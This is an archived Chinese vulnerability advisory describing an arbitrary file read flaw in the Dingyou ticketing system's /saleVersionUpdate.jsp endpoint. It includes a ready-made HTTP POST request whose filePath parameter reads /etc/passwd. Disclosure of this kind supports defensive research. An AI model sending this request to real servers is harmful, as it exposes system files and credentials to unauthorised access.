---
title: 鼎游票务系统 /saleVersionUpdate.jsp 文件读取漏洞
cve: ''
severity: 高危
type: 文件读取
vendor: ''
product: ''
published: '2026-09-29'
poc: Public
language: http
source: https://gobysec.net/updates#
biupoc_url: https://poc.biu.life/ti/MrIXaCP693CXKNs0cdRdJd46zGMciDqlzTVdBIf-BRO9R_P4pvGdIaBtW7UKRzSfhN0s4pJ_fL10Z69wFvFachDpgY-HEjxk4Mdrm4e2ttYc_5wu9IdR
references:
- https://gobysec.net/updates#
---

# 鼎游票务系统 /saleVersionUpdate.jsp 文件读取漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/MrIXaCP693CXKNs0cdRdJd46zGMciDqlzTVdBIf-BRO9R_P4pvGdIaBtW7UKRzSfhN0s4pJ_fL10Z69wFvFachDpgY-HEjxk4Mdrm4e2ttYc_5wu9IdR) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：文件读取
- **收录日期**：2026-09-29
- **PoC 状态**：Public

## 描述

鼎游票务系统是一款面向旅游行业的票务销售与管理业务系统，提供门票销售、订单管理、景区检票等业务功能，广泛应用于景区、场馆等旅游场景。其 /saleVersionUpdate.jsp 接口存在文件读取漏洞，攻击者可构造特殊请求读取服务器上的任意文件，获取系统配置、数据库凭据等敏感信息，进而可能进一步控制服务器。

## PoC

```http
POST /saleVersionUpdate.jsp HTTP/1.1
Host: 
Content-Type: application/x-www-form-urlencoded

filePath=/etc/passwd
```

独立文件：[`pocs/2026/2026_鼎游票务系统-saleversionupdate-jsp-文件读取漏洞.http`](../../pocs/2026/2026_鼎游票务系统-saleversionupdate-jsp-文件读取漏洞.http)


## 参考链接

- https://gobysec.net/updates#
